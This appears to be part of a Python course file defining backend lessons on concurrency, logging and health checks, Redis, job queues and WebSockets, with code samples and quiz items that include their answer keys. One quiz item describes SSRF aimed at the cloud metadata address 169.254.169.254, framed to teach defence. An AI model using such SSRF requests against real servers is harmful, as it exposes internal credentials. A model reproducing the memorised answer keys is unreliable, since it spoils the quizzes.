            question("A link-preview feature is tricked into fetching http://169.254.169.254/. Which attack is this?",
                     ["CSRF", "SSRF", "XSS", "Clickjacking"], 1,
                     "Server-side request forgery makes your server call internal addresses that the attacker can't reach directly."),
        ],
    ),
    "be-concurrency": lesson(
        "A server handles many requests at once using processes, threads or an async event loop. Knowing which to use, and how Python's GIL fits in, prevents the most common performance bugs.",
        [
            section(
                "Processes, threads and the event loop",
                "**Processes** have separate memory and run truly in parallel on several CPU cores; production servers run several worker processes (`uvicorn --workers 4`). **Threads** share memory inside one process. In CPython, the **Global Interpreter Lock (GIL)** lets only one thread run Python bytecode at a time, so threads help while waiting for I/O but not with CPU-heavy work (Python 3.13 added an experimental free-threaded build without the GIL). **Async** code runs many tasks on one thread: whenever a task awaits I/O, the event loop runs another, which makes thousands of concurrent connections cheap.",
                r'''
                import asyncio
                import time


                async def fetch(name: str, seconds: float) -> str:
                    await asyncio.sleep(seconds)        # stands in for a network or database call
                    return name


                async def main() -> None:
                    start = time.perf_counter()
                    for name in ("users", "orders", "stock"):
                        await fetch(name, 0.5)
                    print(f"one after another: {time.perf_counter() - start:.1f}s")      # 1.5s

                    start = time.perf_counter()
                    results = await asyncio.gather(fetch("users", 0.5), fetch("orders", 0.5), fetch("stock", 0.5))
                    print(f"concurrently: {time.perf_counter() - start:.1f}s", results)    # 0.5s


                asyncio.run(main())
                ''',
            ),
            section(
                "Never block the event loop",
                "Inside `async def`, a blocking call such as `time.sleep`, `requests.get` or a synchronous database driver freezes the whole event loop, so every other request on that worker waits. Use async libraries (httpx, asyncpg, PyMongo's async client), or move blocking work to a thread with `asyncio.to_thread`. FastAPI runs plain `def` endpoints in a thread pool, so a sync endpoint is safer than an async one that blocks. Send CPU-heavy work to a process pool or a background job queue.",
                r'''
                import asyncio
                import time

                from fastapi import FastAPI

                app = FastAPI()


                @app.get("/bad")
                async def bad():
                    time.sleep(2)                             # blocks every request on this worker
                    return {"ok": True}


                @app.get("/good")
                async def good():
                    await asyncio.to_thread(time.sleep, 2)    # the event loop keeps serving others
                    return {"ok": True}


                @app.get("/also-fine")
                def also_fine():
                    time.sleep(2)                             # sync endpoint: FastAPI runs it in a thread pool
                    return {"ok": True}
                ''',
            ),
        ],
        [
            "Processes give real parallelism; threads and async give concurrency for I/O-bound work.",
            "The GIL lets one thread run Python bytecode at a time, so use processes for CPU-bound work.",
            "Never call blocking functions inside `async def`; use async libraries or `asyncio.to_thread`.",
            "In production, run several worker processes per machine, roughly one per CPU core.",
        ],
        r'''
        import asyncio
        import time


        def blocking_report() -> str:
            time.sleep(1)                     # a slow synchronous library call
            return "report"


        async def heartbeat(stop: asyncio.Event) -> int:
            beats = 0
            while not stop.is_set():
                await asyncio.sleep(0.1)
                beats += 1
            return beats


        async def run(use_thread: bool) -> None:
            stop = asyncio.Event()
            beat_task = asyncio.create_task(heartbeat(stop))
            await asyncio.sleep(0)            # let the heartbeat start
            start = time.perf_counter()
            if use_thread:
                await asyncio.to_thread(blocking_report)
            else:
                blocking_report()             # freezes the event loop
            stop.set()
            beats = await beat_task
            label = "to_thread" if use_thread else "blocking"
            print(f"{label:9}: {time.perf_counter() - start:.1f}s, heartbeats during the call: {beats}")


        async def main() -> None:
            start = time.perf_counter()
            await asyncio.gather(*(asyncio.sleep(0.3) for _ in range(100)))
            print(f"100 concurrent waits of 0.3s took {time.perf_counter() - start:.2f}s")
            await run(use_thread=False)       # about 1 heartbeat: everything else was stuck
            await run(use_thread=True)        # about 10 heartbeats: the loop stayed responsive


        asyncio.run(main())
        ''',
        [
            question("Which approach speeds up CPU-heavy Python work across several cores?",
                     ["More threads", "asyncio", "Multiple processes", "Longer timeouts"], 2,
                     "The GIL stops threads running Python bytecode in parallel; each process has its own interpreter and GIL."),
            question("What happens if an async endpoint calls time.sleep(2)?",
                     ["Only that request waits", "The event loop, and every request on that worker, is blocked for 2 seconds", "FastAPI moves it to a thread automatically", "It raises an error"], 1,
                     "time.sleep never yields to the event loop. Use `await asyncio.sleep` or `asyncio.to_thread`."),
            question("Why is async good for servers that make many slow network calls?",
                     ["It uses more CPU cores", "One thread can switch between thousands of tasks while they wait for I/O", "It removes the GIL", "It makes each call faster"], 1,
                     "Each await hands control back to the event loop, so waiting costs almost nothing."),
        ],
    ),
    "be-observability": lesson(
        "You can't fix what you can't see. Structured logs, metrics and traces show what a server is doing, and health checks let platforms restart or route around unhealthy instances.",
        [
            section(
                "Logs, metrics and traces",
                "**Logs** record events; write them as structured JSON with a request ID, so you can search and join them. **Metrics** are numbers over time, cheap to store and ideal for dashboards and alerts; for services, track the RED metrics: request **R**ate, **E**rrors and **D**uration (latency percentiles such as p95 and p99, not just averages). **Traces** follow one request across services and show where the time went. OpenTelemetry is the standard toolkit for all three.",
                r'''
                import json
                import logging
                import time


                class JsonFormatter(logging.Formatter):
                    def format(self, record: logging.LogRecord) -> str:
                        entry = {"time": time.strftime("%Y-%m-%dT%H:%M:%S"), "level": record.levelname,
                                 "message": record.getMessage()}
                        entry.update(getattr(record, "fields", {}))
                        return json.dumps(entry)


                handler = logging.StreamHandler()
                handler.setFormatter(JsonFormatter())
                log = logging.getLogger("api")
                log.addHandler(handler)
                log.setLevel(logging.INFO)

                log.info("order created", extra={"fields": {"order_id": 101, "request_id": "f3a9c2", "total": 30}})
                ''',
            ),
            section(
                "Request IDs and timing middleware",
                "Middleware sees every request, so it's the right place to assign a request ID (or reuse an incoming `X-Request-ID`), time the request and write one log line with the method, path, status and duration. Return the ID in a response header so users can quote it to support, and pass it on to downstream services.",
                r'''
                import logging
                import time
                import uuid

                from fastapi import FastAPI, Request

                app = FastAPI()
                log = logging.getLogger("api")


                @app.middleware("http")
                async def access_log(request: Request, call_next):
                    request_id = request.headers.get("x-request-id") or uuid.uuid4().hex[:12]
                    start = time.perf_counter()
                    response = await call_next(request)
                    response.headers["X-Request-ID"] = request_id
                    log.info("request", extra={"fields": {
                        "request_id": request_id, "method": request.method, "path": request.url.path,
                        "status": response.status_code, "duration_ms": round((time.perf_counter() - start) * 1000, 1),
                    }})
                    return response
                ''',
            ),
            section(
                "Health checks and graceful shutdown",
                "Platforms such as Kubernetes and Render probe your service. A **liveness** check answers 'is the process stuck?'; failing it restarts the container. A **readiness** check answers 'can I serve traffic right now?'; failing it takes the instance out of the load balancer, for example while it warms up or can't reach the database. Keep liveness simple, so a slow database doesn't trigger a restart storm. On shutdown, stop accepting new requests and finish the ones in flight. Render uses this app's `/api/health` endpoint.",
                r'''
                from fastapi import FastAPI, Response

                app = FastAPI()
                database_ok = True    # in real code: run SELECT 1 with a short timeout


                @app.get("/livez")
                def liveness():
                    return {"status": "alive"}


                @app.get("/readyz")
                def readiness(response: Response):
                    if not database_ok:
                        response.status_code = 503
                        return {"status": "not ready", "database": "unreachable"}
                    return {"status": "ready"}
                ''',
            ),
        ],
        [
            "Logs record events, metrics measure trends, and traces follow one request across services.",
            "Log JSON with a request ID so you can search and correlate.",
            "Alert on request rate, errors and latency percentiles (p95, p99), not averages.",
            "Liveness restarts stuck processes; readiness routes traffic away from instances that can't serve.",
        ],
        r'''
        import json
        import logging
        import sys
        import time
        import uuid

        from fastapi import FastAPI, HTTPException, Request
        from fastapi.testclient import TestClient


        class JsonFormatter(logging.Formatter):
            def format(self, record: logging.LogRecord) -> str:
                return json.dumps({"level": record.levelname, "message": record.getMessage(),
                                   **getattr(record, "fields", {})})


        handler = logging.StreamHandler(sys.stdout)
        handler.setFormatter(JsonFormatter())
        log = logging.getLogger("api")
        log.addHandler(handler)
        log.setLevel(logging.INFO)

        app = FastAPI()


        @app.middleware("http")
        async def access_log(request: Request, call_next):
            request_id = request.headers.get("x-request-id") or uuid.uuid4().hex[:12]
            start = time.perf_counter()
            response = await call_next(request)
            response.headers["X-Request-ID"] = request_id
            log.info("request", extra={"fields": {
                "request_id": request_id, "method": request.method, "path": request.url.path,
                "status": response.status_code, "duration_ms": round((time.perf_counter() - start) * 1000, 2),
            }})
            return response


        @app.get("/orders/{order_id}")
        def get_order(order_id: int):
            if order_id != 1:
                raise HTTPException(404, "Order not found")
            return {"id": 1}


        client = TestClient(app)
        client.get("/orders/1")                     # logs a 200 line with a new request id
        missing = client.get("/orders/2", headers={"X-Request-ID": "support-ticket-77"})
        print("returned header:", missing.headers["x-request-id"])   # support-ticket-77
        ''',
        [
            question("Which is the best signal to alert on for user-facing latency?",
                     ["Average latency", "p95 or p99 latency", "CPU temperature", "The number of log lines"], 1,
                     "Averages hide the slow tail that real users feel; percentiles show it."),
            question("What should happen when a readiness check fails?",
                     ["The container restarts", "The instance stops receiving traffic until it's ready again", "Logs are deleted", "Nothing"], 1,
                     "Restarting is what a failed liveness check does; readiness only controls routing."),
            question("Why add a request ID to every log line?",
                     ["To make logs bigger", "To find every log line for one request, across services", "For encryption", "HTTP requires it"], 1,
                     "With one ID you can filter all the logs a single failing request produced, even across several services."),
        ],
    ),
    "be-redis": lesson(
        "Redis is an in-memory data store with rich data types and atomic commands. Backends use it as a cache, a rate limiter, a lock service, a session store and a lightweight queue, but it's usually not the system of record.",
        [
            section(
                "Data types and atomic commands",
                "Redis keys point to strings, hashes, lists, sets or sorted sets, and any key can have a TTL. Each command runs atomically, so `INCR` is safe even when many app servers call it at once. Use the `redis` package from Python; in tests, `fakeredis` behaves like Redis without a server.",
                r'''
                # pip install redis   (run a server with: docker run -p 6379:6379 redis)
                import redis

                r = redis.Redis(host="localhost", port=6379, decode_responses=True)

                r.set("greeting", "hello", ex=60)          # a string with a 60-second TTL
                r.incr("page:views")                       # an atomic counter
                r.hset("user:42", mapping={"name": "Ada", "plan": "pro"})
                r.lpush("recent:42", "item-9")             # a list, newest first
                r.ltrim("recent:42", 0, 9)                 # keep only the latest 10
                r.zadd("leaderboard", {"ada": 120, "alan": 95})
                print(r.zrevrange("leaderboard", 0, 2, withscores=True))   # [('ada', 120.0), ('alan', 95.0)]
                ''',
            ),
            section(
                "Cache-aside with TTLs",
                "Read from Redis first. On a miss, load the value from the database, store it with a TTL, and return it. Serialise values as JSON. When the source data changes, delete the key so that the next read reloads it; the TTL limits how stale data can get if an invalidation is ever missed.",
                r'''
                import json


                def get_product(r, product_id: int) -> dict:
                    key = f"product:{product_id}"
                    cached = r.get(key)
                    if cached is not None:
                        return json.loads(cached)                       # hit
                    product = load_product_from_database(product_id)    # miss: the slow path
                    r.set(key, json.dumps(product), ex=300)             # cache for 5 minutes
                    return product


                def update_product(r, product_id: int, changes: dict) -> None:
                    save_product_to_database(product_id, changes)
                    r.delete(f"product:{product_id}")                   # invalidate rather than update
                ''',
            ),
            section(
                "Rate limits and locks",
                "A fixed-window rate limit needs only `INCR` on a per-user key for the current window plus an expiry; send both in one pipeline so that a crash can't leave a key without a TTL. A lock is `SET key value NX EX seconds`: it succeeds only if the key doesn't exist yet, and it expires by itself if the holder crashes. Release a lock only if you still own it, by comparing the stored value in a small Lua script, which Redis runs atomically.",
                r'''
                import time
                import uuid


                def allow_request(r, user_id: str, limit: int = 100, window: int = 60) -> bool:
                    key = f"rate:{user_id}:{int(time.time() // window)}"
                    with r.pipeline() as pipe:             # INCR and EXPIRE together
                        pipe.incr(key)
                        pipe.expire(key, window)
                        count, _ = pipe.execute()
                    return count <= limit


                RELEASE = """
                if redis.call('get', KEYS[1]) == ARGV[1] then
                  return redis.call('del', KEYS[1])
                end
                return 0
                """


                def with_lock(r, name: str, work, ttl: int = 30):
                    token = str(uuid.uuid4())
                    if not r.set(f"lock:{name}", token, nx=True, ex=ttl):
                        return None                        # someone else holds the lock
                    try:
                        return work()
                    finally:
                        r.eval(RELEASE, 1, f"lock:{name}", token)   # delete only our own lock
                ''',
            ),
        ],
        [
            "Redis commands are atomic; `INCR`, `SET NX` and Lua scripts coordinate many servers safely.",
            "Cache-aside: read Redis, fall back to the database, store with a TTL, and delete keys on writes.",
            "Always set TTLs on cache, rate-limit and lock keys.",
            "A lock must expire on its own and be released only by its owner.",
            "Redis is in memory: treat it as a cache unless you've configured persistence and replication on purpose.",
        ],
        r'''
        # pip install redis "fakeredis[lua]"
        import json
        import time
        import uuid

        import fakeredis                    # an in-memory stand-in; use redis.Redis(...) in real code

        r = fakeredis.FakeRedis(decode_responses=True)
        database_reads = []


        def slow_lookup(product_id: int) -> dict:
            database_reads.append(product_id)
            return {"id": product_id, "name": f"Product {product_id}", "price": 9.99}


        def get_product(product_id: int) -> dict:
            key = f"product:{product_id}"
            if (cached := r.get(key)) is not None:
                return json.loads(cached)
            product = slow_lookup(product_id)
            r.set(key, json.dumps(product), ex=300)
            return product


        def allow_request(user_id: str, limit: int = 3, window: int = 60) -> bool:
            key = f"rate:{user_id}:{int(time.time() // window)}"
            with r.pipeline() as pipe:
                pipe.incr(key)
                pipe.expire(key, window)
                count, _ = pipe.execute()
            return count <= limit


        RELEASE = """
        if redis.call('get', KEYS[1]) == ARGV[1] then return redis.call('del', KEYS[1]) end
        return 0
        """


        def acquire(name: str, ttl: int = 30) -> str | None:
            token = str(uuid.uuid4())
            return token if r.set(f"lock:{name}", token, nx=True, ex=ttl) else None


        def release(name: str, token: str) -> bool:
            return r.eval(RELEASE, 1, f"lock:{name}", token) == 1


        assert get_product(7) == get_product(7) and database_reads == [7]    # the second call is a cache hit
        assert 0 < r.ttl("product:7") <= 300
        assert [allow_request("ada") for _ in range(4)] == [True, True, True, False]
        token = acquire("nightly-report")
        assert token and acquire("nightly-report") is None                   # already held
        assert not release("nightly-report", "someone-else")                 # can't release another's lock
        assert release("nightly-report", token) and acquire("nightly-report")
        print("all checks passed")
        ''',
        [
            question("Why is `INCR` safe for counting requests across many app servers?",
                     ["Redis executes each command atomically", "Each server has its own Redis", "INCR retries automatically", "It isn't safe"], 0,
                     "Redis applies commands one at a time, so two concurrent increments can't overwrite each other."),
            question("What does `SET lock:job abc NX EX 30` do?",
                     ["Always overwrites the lock", "Sets the key only if it doesn't exist, with a 30-second expiry", "Deletes the lock after 30 requests", "Creates 30 locks"], 1,
                     "NX means 'only if not exists', and EX sets the TTL in seconds: a lock that frees itself if the holder dies."),
            question("In cache-aside, what should happen to the cached value when the database row changes?",
                     ["Nothing: wait for the TTL", "Delete the cache key so that the next read reloads it", "Double the TTL", "Copy the whole database into Redis"], 1,
                     "Deleting is simple and idempotent; the next read repopulates the cache with fresh data."),
        ],
    ),
    "be-jobs": lesson(
        "Slow or unreliable work, such as sending emails, building reports, processing images or calling third parties, shouldn't run inside a web request. Put a job on a queue, return quickly, and let workers process it with retries, timeouts and idempotency.",
        [
            section(
                "Why and when to go async",
                "A request should finish in well under a second. Anything slower, or anything that depends on a flaky external service, moves to a background job. The request records what needs doing, enqueues a job and returns immediately, for example with `202 Accepted`. Workers run as separate processes and can be scaled on queue length.\n\n"
                "FastAPI's `BackgroundTasks` runs a function after the response, in the same process. It's fine for small, best-effort work, but the work is lost if the process restarts. Use a durable queue (Celery, RQ, Dramatiq, arq, or a cloud queue such as SQS) for anything that must happen.",
                r'''
                from fastapi import BackgroundTasks, FastAPI

                app = FastAPI()


                def send_welcome_email(address: str) -> None:
                    ...                                        # call the email provider


                @app.post("/signup", status_code=201)
                def signup(email: str, background: BackgroundTasks) -> dict:
                    # ...create the user in the database...
                    background.add_task(send_welcome_email, email)    # runs after the response is sent
                    return {"email": email}
                ''',
            ),
            section(
                "Workers, retries and backoff",
                "A worker loops: take a job, run it, acknowledge it. On a temporary failure, retry with exponential backoff plus random jitter (about 1 s, 2 s, 4 s...) so that many failing jobs don't retry in lockstep and overload the service again. After a maximum number of attempts, move the job to a dead-letter queue for a person to inspect. With Celery, these are options on the task:",
                r'''
                # pip install celery redis     worker: celery -A tasks worker --loglevel=info
                from celery import Celery

                app = Celery("tasks", broker="redis://localhost:6379/0")


                @app.task(
                    bind=True,
                    autoretry_for=(ConnectionError, TimeoutError),
                    retry_backoff=True,          # exponential delays between attempts
                    retry_jitter=True,
                    max_retries=5,
                    acks_late=True,              # acknowledge after the work, so a crash re-delivers the job
                )
                def send_welcome_email(self, user_id: int) -> None:
                    ...


                # In the web app:  send_welcome_email.delay(user_id)
                ''',
            ),
            section(
                "Idempotency: jobs run at least once",
                "Queues deliver jobs *at least once*: a worker can crash after doing the work but before acknowledging it, and the job then runs again. Design every job so that running it twice has the same effect as running it once: check a 'done' marker, rely on unique constraints, or pass an idempotency key to external APIs. Pass IDs rather than whole objects, so the job reads fresh data when it runs.",
                r'''
                def send_welcome_email_job(db, email_provider, user_id: int) -> None:
                    user = db.get_user(user_id)                     # fresh data at run time
                    if user is None or user.welcome_sent_at:        # deleted, or done by an earlier attempt
                        return
                    email_provider.send(to=user.email, template="welcome",
                                        idempotency_key=f"welcome-{user_id}")   # the provider ignores repeats
                    db.mark_welcome_sent(user_id)
                ''',
            ),
        ],
        [
            "Keep requests fast: enqueue slow or flaky work and return immediately.",
            "`BackgroundTasks` is in-process and best-effort; use a durable queue for work that must happen.",
            "Retry temporary failures with exponential backoff and jitter; dead-letter permanent failures.",
            "Delivery is at least once, so make every job idempotent.",
            "Pass IDs to jobs, and load fresh data when the job runs.",
        ],
        r'''
        import random
        from collections import deque
        from dataclasses import dataclass, field


        class TemporaryError(Exception):
            """A failure worth retrying, such as a timeout."""


        @dataclass
        class Job:
            name: str
            args: dict
            attempts: int = 0


        @dataclass
        class Worker:
            handlers: dict
            max_attempts: int = 4
            queue: deque = field(default_factory=deque)
            dead_letters: list = field(default_factory=list)
            delays: list = field(default_factory=list)       # the backoff we would sleep for

            def enqueue(self, name: str, **args) -> None:
                self.queue.append(Job(name, args))

            def run_until_empty(self) -> None:
                while self.queue:
                    job = self.queue.popleft()
                    job.attempts += 1
                    try:
                        self.handlers[job.name](**job.args)
                    except TemporaryError:
                        if job.attempts >= self.max_attempts:
                            self.dead_letters.append(job)      # give up: a person will look at it
                        else:
                            delay = 2 ** (job.attempts - 1) * random.uniform(0.5, 1.5)   # backoff + jitter
                            self.delays.append(round(delay, 2))
                            self.queue.append(job)             # a real queue would delay redelivery


        sent: set[int] = set()            # stands in for a 'welcome_sent_at' column
        provider_calls: list[int] = []
        flaky = {"failures_left": 2}


        def send_welcome_email(user_id: int) -> None:
            if user_id in sent:                                # idempotent: already done
                return
            if flaky["failures_left"] > 0:
                flaky["failures_left"] -= 1
                raise TemporaryError("email provider timed out")
            provider_calls.append(user_id)
            sent.add(user_id)


        def always_down(user_id: int) -> None:
            raise TemporaryError("service unavailable")


        worker = Worker({"welcome": send_welcome_email, "sync": always_down})
        worker.enqueue("welcome", user_id=1)
        worker.enqueue("welcome", user_id=1)                   # a duplicate delivery
        worker.enqueue("sync", user_id=1)
        worker.run_until_empty()

        assert provider_calls == [1]                           # sent once despite failures and a duplicate
        assert [job.name for job in worker.dead_letters] == ["sync"]
        assert len(worker.delays) == 2 + 3                     # 2 retries for welcome, 3 for sync
        print("backoff delays (s):", worker.delays)
        ''',
        [
            question("A signup request must send a welcome email through a provider that sometimes takes 10 seconds. What's the best approach?",
                     ["Send it inside the request and make the user wait", "Enqueue a background job and return immediately", "Skip the email", "Retry in a tight loop inside the request"], 1,
                     "The user gets a fast response, and the worker can retry the email without holding a request open."),
            question("Why add random jitter to exponential backoff?",
                     ["To make retries faster", "So that many failed jobs don't all retry at the same moment and overload the service again", "To hide errors", "HTTP requires it"], 1,
                     "Without jitter, failures that happened together retry together, creating repeated traffic spikes."),
            question("Most queues deliver jobs 'at least once'. What must your jobs therefore be?",
                     ["Fast", "Idempotent", "Synchronous", "Written in Python"], 1,
                     "A job can run twice after a crash, so running it again must have no extra effect."),
        ],
    ),
    "be-realtime": lesson(
        "HTTP is request and response, but many apps need the server to push data: chat messages, notifications, live dashboards. Polling, long polling, server-sent events and WebSockets each trade simplicity against capability.",
        [
            section(
                "Choosing a technique",
                "- **Polling**: the client asks every few seconds. Simple and works everywhere, but wasteful and laggy.\n"
                "- **Long polling**: the server holds each request open until there's news or a timeout, then the client asks again. Fewer empty responses.\n"
                "- **Server-sent events (SSE)**: one long HTTP response that streams `data:` lines from server to client. One-way, reconnects automatically in the browser (`EventSource`), and passes through most proxies. Great for notifications, progress and streaming AI answers.\n"
                "- **WebSockets**: a full two-way connection, upgraded from an HTTP request. Needed when the client also sends often: chat, games, collaborative editing.",
                r'''
                // Server-sent events: one-way, and the browser reconnects automatically
                const events = new EventSource('/jobs/42/progress')
                events.onmessage = (event) => console.log('progress', event.data)

                // WebSocket: two-way
                const socket = new WebSocket(`ws://${location.host}/ws/chat/general`)
                socket.onmessage = (event) => console.log('message', event.data)
                socket.onopen = () => socket.send('hello everyone')
                ''',
                "javascript",
            ),
            section(
                "WebSockets in FastAPI",
                "Accept the connection, then loop receiving messages. A small manager keeps track of the open sockets in each room and broadcasts to them. `WebSocketDisconnect` is raised when a client goes away; always remove that connection from your shared state.",
                r'''
                from collections import defaultdict

                from fastapi import FastAPI, WebSocket, WebSocketDisconnect

                app = FastAPI()


                class Rooms:
                    def __init__(self) -> None:
                        self.members: dict[str, set[WebSocket]] = defaultdict(set)

                    async def join(self, room: str, ws: WebSocket) -> None:
                        await ws.accept()
                        self.members[room].add(ws)

                    def leave(self, room: str, ws: WebSocket) -> None:
                        self.members[room].discard(ws)

                    async def broadcast(self, room: str, message: str) -> None:
                        for ws in list(self.members[room]):
                            await ws.send_text(message)


                rooms = Rooms()


                @app.websocket("/ws/chat/{room}")
                async def chat(ws: WebSocket, room: str) -> None:
                    await rooms.join(room, ws)
                    try:
                        while True:
                            text = await ws.receive_text()
                            await rooms.broadcast(room, text)
                    except WebSocketDisconnect:
                        rooms.leave(room, ws)
                ''',
            ),
            section(
                "Server-sent events, and scaling out",
                "An SSE endpoint is a streaming response with the `text/event-stream` media type; each event is a `data: ...` line followed by a blank line. Connections stay open for a long time, so use async code, send occasional heartbeats, and set timeouts.\n\n"
                "With several server instances, a user's connection lives on one instance, but the message for them may arrive at another. Publish messages to a shared channel (Redis pub/sub, NATS or a managed service) that every instance subscribes to, and let each instance forward messages to its own local connections.",
                r'''
                import asyncio

                from fastapi.responses import StreamingResponse


                @app.get("/jobs/{job_id}/progress")
                async def progress(job_id: int) -> StreamingResponse:
                    async def events():
                        for percent in range(0, 101, 25):
                            yield f"data: {percent}\n\n"          # one SSE event
                            await asyncio.sleep(0.5)
                        yield "event: done\ndata: complete\n\n"
                    return StreamingResponse(events(), media_type="text/event-stream")
                ''',
            ),
        ],
        [
            "Polling is simplest; SSE streams from server to client; WebSockets are two-way.",
            "Prefer SSE for notifications, progress and token streaming, and WebSockets for chat and collaboration.",
            "Always handle disconnects and clean up connection state.",
            "Long-lived connections need async servers, heartbeats and timeouts.",
            "With many instances, fan messages out through a shared pub/sub channel.",
        ],
        r'''
        import asyncio
        from collections import defaultdict

        from fastapi import FastAPI, WebSocket, WebSocketDisconnect
        from fastapi.responses import StreamingResponse
        from fastapi.testclient import TestClient

        app = FastAPI()
        rooms: dict[str, set[WebSocket]] = defaultdict(set)


        @app.websocket("/ws/chat/{room}")
        async def chat(ws: WebSocket, room: str) -> None:
            await ws.accept()
            rooms[room].add(ws)
            try:
                while True:
                    text = await ws.receive_text()
                    for member in list(rooms[room]):
                        await member.send_text(text)
            except WebSocketDisconnect:
                rooms[room].discard(ws)


        @app.get("/jobs/{job_id}/progress")
        async def progress(job_id: int) -> StreamingResponse:
            async def events():
                for percent in (0, 50, 100):
                    yield f"data: job {job_id} at {percent}%\n\n"
                    await asyncio.sleep(0.01)
            return StreamingResponse(events(), media_type="text/event-stream")


        with TestClient(app) as client:
            with client.websocket_connect("/ws/chat/general") as alice, \
                    client.websocket_connect("/ws/chat/general") as bob:
                alice.send_text("hi bob")
                assert alice.receive_text() == "hi bob"     # the sender sees it too
                assert bob.receive_text() == "hi bob"

            with client.stream("GET", "/jobs/7/progress") as response:
                assert response.headers["content-type"].startswith("text/event-stream")
                lines = [line for line in response.iter_lines() if line]
            assert lines == ["data: job 7 at 0%", "data: job 7 at 50%", "data: job 7 at 100%"]
        print("all checks passed")
        ''',
        [
            question("Which technique fits streaming a long AI answer, token by token, to the browser?",
                     ["Polling every 5 seconds", "Server-sent events", "Email", "A cron job"], 1,
                     "SSE is a simple one-way stream from server to browser, which is exactly what token streaming needs."),
            question("Your chat app runs on 3 servers behind a load balancer. Alice is connected to server 1 and Bob to server 2. How does Alice's message reach Bob?",
                     ["It can't", "Each server publishes messages to a shared pub/sub channel and forwards them to its own connections", "The browser connects to all 3 servers", "Through HTTP caching"], 1,
                     "A shared channel (Redis pub/sub, NATS or similar) lets every instance see every message."),
            question("What must a WebSocket handler do when `WebSocketDisconnect` is raised?",
                     ["Reconnect automatically", "Remove the connection from any shared state", "Restart the server", "Nothing"], 1,
                     "Otherwise broadcasts keep trying dead sockets and memory leaks."),
        ],
    ),
}
